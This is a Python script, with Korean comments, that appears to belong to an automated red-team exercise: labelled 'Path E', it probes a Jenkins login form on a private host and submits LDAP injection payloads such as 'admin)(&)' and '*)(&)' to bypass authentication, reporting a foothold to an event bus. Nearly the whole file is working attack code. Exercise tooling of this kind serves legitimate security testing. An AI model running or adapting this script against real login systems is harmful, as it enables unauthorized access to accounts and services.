"""Path E — LDAP 인젝션 로그인 우회 (T1190 + T1078.003).

jenkins-old:8080 로그인 폼에 LDAP 메타문자를 주입하여 인증을 우회한다.
"""

from __future__ import annotations

import os

import requests

from lib.event_bus import publish

TARGET = os.environ.get("LDAP_HOST", "10.66.10.32")
PORT = 8080
LOGIN_URL = f"http://{TARGET}:{PORT}/login"

INJECTION_PAYLOADS = [
    {"username": "admin)(&)", "password": "anything"},
    {"username": "*)(&)", "password": "anything"},
    {"username": "admin)(|(uid=*)", "password": "anything"},
]


def probe_login() -> bool:
    try:
        r = requests.get(f"http://{TARGET}:{PORT}/", timeout=5)
        return r.status_code in (200, 302)
    except Exception:
        return False


def try_injection(payload: dict) -> bool:
    try:
        r = requests.post(LOGIN_URL, data=payload, timeout=10, allow_redirects=False)
        if r.status_code in (302, 303) and "dashboard" in r.headers.get("Location", ""):
            return True
        if r.status_code == 200 and ("dashboard" in r.text.lower() or "admin" in r.text.lower()):
            return True
    except Exception as e:
        print(f"[red] injection request failed: {e}")
    return False


if __name__ == "__main__":
    publish("red.attempt.started", {"attempt": "E", "path": "initial_access"})
    print("[red] Path E — LDAP 인젝션 로그인 우회")

    if not probe_login():
        print("[red] 로그인 페이지 미응답")
        publish("red.done", {"summary": "로그인 페이지 미응답"})
        raise SystemExit(0)

    for payload in INJECTION_PAYLOADS:
        print(f"[red] trying: {payload['username']}")
        if try_injection(payload):
            print(f"[red] LDAP injection 성공: {payload['username']}")
            publish("red.foothold", {
                "host": "jenkins-old", "user": "admin", "uid": 0, "path": "E",
                "access_type": "web_admin",
            })
            break
    else:
        print("[red] 모든 인젝션 실패")
        publish("red.stage.result", {"stage": "ldap_inject", "ok": False})

    publish("red.done", {"summary": "LDAP 인젝션 완료"})
